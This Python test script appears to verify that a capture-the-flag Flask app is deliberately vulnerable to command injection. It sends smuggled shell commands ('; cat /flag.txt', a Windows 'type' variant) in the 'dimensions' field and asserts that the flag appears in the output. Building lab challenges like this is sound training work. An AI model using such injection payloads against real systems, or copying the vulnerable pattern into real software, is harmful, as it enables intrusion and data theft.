import sys
import os

sys.path.insert(0, os.path.dirname(__file__))

import app

client = app.app.test_client()

# 1. Test conversion standard
r_std = client.post('/api/convert', json={
    'filename': 'avatar.png',
    'dimensions': '200x200',
    'quality': '90'
}).get_json()

assert r_std.get('success') is True, f"Standard conversion failed: {r_std}"
assert '200x200' in r_std.get('command_executed', '')

# 2. Test injection de commande
if os.name == 'nt':
    # Sur Windows pour le test unitaire local
    flag_file = os.path.join(os.path.dirname(__file__), "flag.txt")
    payload = f"100x100 & type {flag_file} & echo done"
else:
    # Sur Linux (Docker)
    payload = "100x100; cat /flag.txt; echo done"

r_inj = client.post('/api/convert', json={
    'filename': 'avatar.png',
    'dimensions': payload,
    'quality': '80'
}).get_json()

output = r_inj.get('output', '')
print("Command Injection Output:", output)
assert 'CTF{' in output and 'c0mm4nd_1nj3ct10n_3x3c_sh3ll' in output, f"Flag not found in injection output: {output}"

print("SUCCESS: Command Injection unit test verified perfectly!")
